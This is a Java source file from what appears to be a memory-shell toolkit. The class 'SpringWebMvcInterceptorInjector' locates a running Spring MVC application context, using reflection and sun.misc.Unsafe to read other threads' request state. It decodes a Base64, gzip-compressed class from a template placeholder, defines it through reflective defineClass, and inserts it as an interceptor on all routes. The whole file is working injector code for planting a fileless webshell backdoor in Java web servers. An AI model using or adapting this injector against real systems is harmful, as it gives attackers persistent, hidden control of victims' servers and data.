package com.reajason.javaweb.memshell.injector.springwebmvc;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.PrintStream;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

/**
 * @author ReaJason
 * @since 2024/12/22
 */
public class SpringWebMvcInterceptorInjector {

    private static String msg = "";
    private static boolean ok = false;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public SpringWebMvcInterceptorInjector() {
        if (ok) {
            return;
        }
        Object context = null;
        try {
            context = getContext();
        } catch (Throwable e) {
            msg += "context error: " + getErrorMessage(e);
        }
        if (context == null) {
            msg += "context not found";
        } else {
            try {
                Object shell = getShell(context);
                msg += "context: [" + context + "] ";
                inject(context, shell);
                msg += "[/*] ready\n";
            } catch (Throwable e) {
                msg += "failed " + getErrorMessage(e) + "\n";
            }
        }
        ok = true;
        System.out.println(msg);
    }

    public Object getContext() throws Exception {
        // 1. 请求线程：DispatcherServlet 会把当前 WebApplicationContext 放进请求属性
        Object context = getContextFromRequest();
        if (context != null) {
            return context;
        }

        // 2. 非请求线程：从 Spring 的全局注册表里找上下文
        for (ClassLoader classLoader : candidateClassLoaders()) {
            // Spring Boot：静态 shutdownHook.contexts，与底层 Web 容器无关
            context = getContextFromSpringBoot(classLoader);
            if (context != null) {
                return context;
            }
            // ContextLoaderListener / 手工初始化绑定的静态上下文（Spring 5、6 都有）
            context = getContextFromContextLoader(classLoader);
            if (context != null) {
                return context;
            }
            // Spring 5 及更低版本：LiveBeansView（Spring 6 已移除，加载失败直接跳过）
            context = getContextFromLiveBeansView(classLoader);
            if (context != null) {
                return context;
            }
        }

        // 3. 从其他线程的 RequestContextHolder 里取在途请求的上下文
        return getContextFromRequestThreads();
    }

    /**
     * 请求线程：DispatcherServlet 把当前 WebApplicationContext 放进请求属性；
     * 由其他 Servlet 处理时，根上下文挂在 ServletContext 上。
     */
    private Object getContextFromRequest() {
        ClassLoader classLoader = Thread.currentThread().getContextClassLoader();
        try {
            Object requestAttributes = invokeMethod(classLoader.loadClass("org.springframework.web.context.request.RequestContextHolder"), "getRequestAttributes");
            if (requestAttributes == null) {
                return null;
            }
            Object request = invokeMethod(requestAttributes, "getRequest");
            Object context = invokeMethod(request, "getAttribute", new Class[]{String.class}, new Object[]{"org.springframework.web.servlet.DispatcherServlet.CONTEXT"});
            context = findContextWithHandlerMapping(context);
            if (context != null) {
                return context;
            }
            Object servletContext = invokeMethod(request, "getServletContext");
            context = invokeMethod(servletContext, "getAttribute", new Class[]{String.class}, new Object[]{"org.springframework.web.context.WebApplicationContext.ROOT"});
            return findContextWithHandlerMapping(context);
        } catch (Throwable ignored) {
            return null;
        }
    }

    /**
     * 注入线程的 TCCL 不一定是 webapp ClassLoader（后台线程可能继承到系统 ClassLoader），
     * 所以把当前线程、注入器自身和所有存活线程的 TCCL 都作为候选。
     */
    private Set<ClassLoader> candidateClassLoaders() {
        Set<ClassLoader> classLoaders = new LinkedHashSet<ClassLoader>();
        classLoaders.add(Thread.currentThread().getContextClassLoader());
        classLoaders.add(getClass().getClassLoader());
        for (Thread thread : Thread.getAllStackTraces().keySet()) {
            classLoaders.add(thread.getContextClassLoader());
        }
        classLoaders.remove(null);
        return classLoaders;
    }

    /**
     * Spring Boot：SpringApplication.run 会把创建的上下文注册到静态
     * SpringApplication.shutdownHook.contexts，与底层 Web 容器无关，
     * 非请求线程也能拿到。字段在 Boot 2.7 ~ 4.x 均存在。
     */
    @SuppressWarnings("unchecked")
    private Object getContextFromSpringBoot(ClassLoader classLoader) {
        try {
            Object shutdownHook = getStaticFieldValue(classLoader.loadClass("org.springframework.boot.SpringApplication"), "shutdownHook");
            Object contexts = getFieldValue(shutdownHook, "contexts");
            if (!(contexts instanceof Set)) {
                return null;
            }
            Class<?> webApplicationContextClass = classLoader.loadClass("org.springframework.web.context.WebApplicationContext");
            for (Object context : (Set<Object>) contexts) {
                if (context == null || !webApplicationContextClass.isAssignableFrom(context.getClass())) {
                    continue;
                }
                Object mvcContext = findContextWithHandlerMapping(context);
                if (mvcContext != null) {
                    return mvcContext;
                }
            }
            return null;
        } catch (Throwable ignored) {
            return null;
        }
    }

    private Object getContextFromContextLoader(ClassLoader classLoader) {
        try {
            Object context = invokeMethod(classLoader.loadClass("org.springframework.web.context.ContextLoader"), "getCurrentWebApplicationContext");
            return findContextWithHandlerMapping(context);
        } catch (Throwable ignored) {
            return null;
        }
    }

    @SuppressWarnings("unchecked")
    private Object getContextFromLiveBeansView(ClassLoader classLoader) {
        try {
            Object applicationContexts = getFieldValue(classLoader.loadClass("org.springframework.context.support.LiveBeansView").newInstance(), "applicationContexts");
            if (applicationContexts != null) {
                for (Object context : (Set<Object>) applicationContexts) {
                    if (context != null && classLoader.loadClass("org.springframework.web.context.WebApplicationContext").isAssignableFrom(context.getClass())) {
                        Object mvcContext = findContextWithHandlerMapping(context);
                        if (mvcContext != null) {
                            return mvcContext;
                        }
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    /**
     * 容器无关的兜底：Spring 的 RequestContextHolder 是 ThreadLocal，正常情况下后台线程读不到，
     * 但通过 Unsafe 可以读取其他请求线程的 ThreadLocalMap，拿到在途请求上的
     * DispatcherServlet.CONTEXT。要求注入时至少有一个请求正在处理。
     */
    private Object getContextFromRequestThreads() {
        for (ClassLoader classLoader : candidateClassLoaders()) {
            try {
                Class<?> holderClass = classLoader.loadClass("org.springframework.web.context.request.RequestContextHolder");
                Object requestAttributesHolder = getStaticFieldValue(holderClass, "requestAttributesHolder");
                Object inheritableHolder = null;
                try {
                    inheritableHolder = getStaticFieldValue(holderClass, "inheritableRequestAttributesHolder");
                } catch (Throwable ignored) {
                }

                Object unsafe = getUnsafe();
                if (unsafe == null) {
                    return null;
                }
                Method objectFieldOffset = unsafe.getClass().getMethod("objectFieldOffset", Field.class);
                Method getObject = unsafe.getClass().getMethod("getObject", Object.class, long.class);
                long threadLocalsOffset = (Long) objectFieldOffset.invoke(unsafe, Thread.class.getDeclaredField("threadLocals"));
                Class<?> threadLocalMapClass = Class.forName("java.lang.ThreadLocal$ThreadLocalMap");
                long tableOffset = (Long) objectFieldOffset.invoke(unsafe, threadLocalMapClass.getDeclaredField("table"));

                for (Thread thread : Thread.getAllStackTraces().keySet()) {
                    Object context = contextFromRequestThread(thread, requestAttributesHolder, inheritableHolder,
                            unsafe, objectFieldOffset, getObject, threadLocalsOffset, tableOffset);
                    if (context != null) {
                        return context;
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private Object contextFromRequestThread(Thread thread, Object requestAttributesHolder, Object inheritableHolder,
                                            Object unsafe, Method objectFieldOffset, Method getObject,
                                            long threadLocalsOffset, long tableOffset) {
        try {
            Object threadLocals = getObject.invoke(unsafe, thread, threadLocalsOffset);
            if (threadLocals == null) {
                return null;
            }
            Object[] table = (Object[]) getObject.invoke(unsafe, threadLocals, tableOffset);
            if (table == null) {
                return null;
            }
            for (Object entry : table) {
                if (entry == null) {
                    continue;
                }
                Object key = ((java.lang.ref.Reference<?>) entry).get();
                if (key != requestAttributesHolder && key != inheritableHolder) {
                    continue;
                }
                long valueOffset = (Long) objectFieldOffset.invoke(unsafe, entry.getClass().getDeclaredField("value"));
                Object attributes = getObject.invoke(unsafe, entry, valueOffset);
                if (attributes == null) {
                    continue;
                }
                Object request = invokeMethod(attributes, "getRequest");
                Object context = invokeMethod(request, "getAttribute", new Class[]{String.class},
                        new Object[]{"org.springframework.web.servlet.DispatcherServlet.CONTEXT"});
                Object mvcContext = findContextWithHandlerMapping(context);
                if (mvcContext != null) {
                    return mvcContext;
                }
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private Object findContextWithHandlerMapping(Object context) {
        for (Object current = context; current != null; current = getParent(current)) {
            if (getHandlerMapping(current) != null) {
                return current;
            }
        }
        return null;
    }

    private Object getHandlerMapping(Object context) {
        final Class<?> mappingClass;
        try {
            mappingClass = context.getClass().getClassLoader()
                    .loadClass("org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping");
        } catch (Throwable ignored) {
            return null;
        }
        if (isLocalBean(context, "requestMappingHandlerMapping")) {
            try {
                Object mapping = invokeMethod(context, "getBean", new Class[]{String.class},
                        new Object[]{"requestMappingHandlerMapping"});
                if (mappingClass.isInstance(mapping)) {
                    return mapping;
                }
            } catch (Throwable ignored) {
            }
        }
        try {
            Map<?, ?> mappings = (Map<?, ?>) invokeMethod(context, "getBeansOfType",
                    new Class[]{Class.class, boolean.class, boolean.class}, new Object[]{mappingClass, true, true});
            return mappings.isEmpty() ? null : mappings.values().iterator().next();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private boolean isLocalBean(Object context, String name) {
        try {
            return Boolean.TRUE.equals(invokeMethod(context, "containsLocalBean", new Class[]{String.class},
                    new Object[]{name}));
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Object getParent(Object context) {
        try {
            return invokeMethod(context, "getParent");
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object getStaticFieldValue(Class<?> clazz, String name) throws Exception {
        Field field = clazz.getDeclaredField(name);
        field.setAccessible(true);
        return field.get(null);
    }

    private static Object getUnsafe() {
        try {
            Class<?> unsafeClass = Class.forName("sun.misc.Unsafe");
            Field field = unsafeClass.getDeclaredField("theUnsafe");
            field.setAccessible(true);
            return field.get(null);
        } catch (Throwable ignored) {
            return null;
        }
    }

    @SuppressWarnings("all")
    private Object getShell(Object context) throws Exception {
        // shell 必须定义在上下文所在的 ClassLoader 里，否则它实现的 HandlerInterceptor
        // 与容器里的 Spring 接口不是同一个类
        ClassLoader classLoader = context.getClass().getClassLoader();
        if (classLoader == null) {
            classLoader = Thread.currentThread().getContextClassLoader();
        }
        Object interceptor = null;
        try {
            interceptor = classLoader.loadClass(getClassName()).newInstance();
        } catch (Exception e) {
            byte[] clazzByte = gzipDecompress(decodeBase64(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod("defineClass", byte[].class, int.class, int.class);
            defineClass.setAccessible(true);
            Class<?> clazz = (Class<?>) defineClass.invoke(classLoader, clazzByte, 0, clazzByte.length);
            interceptor = clazz.newInstance();
        }
        return interceptor;
    }

    @SuppressWarnings("unchecked")
    public void inject(Object context, Object interceptor) throws Exception {
        Object abstractHandlerMapping = getHandlerMapping(findContextWithHandlerMapping(context));
        if (abstractHandlerMapping == null) {
            throw new IllegalStateException("RequestMappingHandlerMapping not found in the web application context or its parents");
        }
        List<Object> adaptedInterceptors = (List<Object>) getFieldValue(abstractHandlerMapping, "adaptedInterceptors");
        for (Object adaptedInterceptor : adaptedInterceptors) {
            if (adaptedInterceptor.getClass().getName().equals(getClassName())) {
                return;
            }
        }
        adaptedInterceptors.add(interceptor);
    }

    @Override
    public String toString() {
        return msg;
    }

    @SuppressWarnings("all")
    public static Object invokeMethod(Object obj, String methodName) throws
            Exception {
        return invokeMethod(obj, methodName, new Class[0], new Object[0]);
    }

    @SuppressWarnings("all")
    public static Object invokeMethod(Object obj, String methodName, Class<?>[] paramClazz, Object[] param) throws
            Exception {
        Class<?> clazz = (obj instanceof Class) ? (Class<?>) obj : obj.getClass();
        Method method = null;
        while (clazz != null && method == null) {
            try {
                if (paramClazz == null) {
                    method = clazz.getDeclaredMethod(methodName);
                } else {
                    method = clazz.getDeclaredMethod(methodName, paramClazz);
                }
            } catch (NoSuchMethodException e) {
                clazz = clazz.getSuperclass();
            }
        }
        if (method == null) {
            throw new NoSuchMethodException("Method not found: " + methodName);
        }
        method.setAccessible(true);
        return method.invoke(obj instanceof Class ? null : obj, param);
    }

    @SuppressWarnings("all")
    public static byte[] decodeBase64(String base64Str) throws Exception {
        Class<?> decoderClass;
        try {
            decoderClass = Class.forName("java.util.Base64");
            Object decoder = decoderClass.getMethod("getDecoder").invoke(null);
            return (byte[]) decoder.getClass().getMethod("decode", String.class).invoke(decoder, base64Str);
        } catch (Exception ignored) {
            decoderClass = Class.forName("sun.misc.BASE64Decoder");
            return (byte[]) decoderClass.getMethod("decodeBuffer", String.class).invoke(decoderClass.newInstance(), base64Str);
        }
    }

    @SuppressWarnings("all")
    public static byte[] gzipDecompress(byte[] compressedData) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzipInputStream = null;

        try {
            gzipInputStream = new GZIPInputStream(new ByteArrayInputStream(compressedData));
            byte[] buffer = new byte[4096];
            int n;
            while ((n = gzipInputStream.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
        } finally {
            if (gzipInputStream != null) {
                try {
                    gzipInputStream.close();
                } catch (IOException ignored) {
                }
            }
            out.close();
        }
        return out.toByteArray();
    }

    @SuppressWarnings("all")
    public static Field getField(Object obj, String name) throws NoSuchFieldException, IllegalAccessException {
        for (Class<?> clazz = obj.getClass();
             clazz != Object.class;
             clazz = clazz.getSuperclass()) {
            try {
                return clazz.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {

            }
        }
        throw new NoSuchFieldException(obj.getClass().getName() + " Field not found: " + name);
    }


    @SuppressWarnings("all")
    public static Object getFieldValue(Object obj, String name) throws NoSuchFieldException, IllegalAccessException {
        try {
            Field field = getField(obj, name);
            field.setAccessible(true);
            return field.get(obj);
        } catch (NoSuchFieldException ignored) {
        }
        return null;
    }

    @SuppressWarnings("all")
    private String getErrorMessage(Throwable throwable) {
        PrintStream printStream = null;
        try {
            ByteArrayOutputStream outputStream = new ByteArrayOutputStream();
            printStream = new PrintStream(outputStream);
            throwable.printStackTrace(printStream);
            return outputStream.toString();
        } finally {
            if (printStream != null) {
                printStream.close();
            }
        }
    }
}
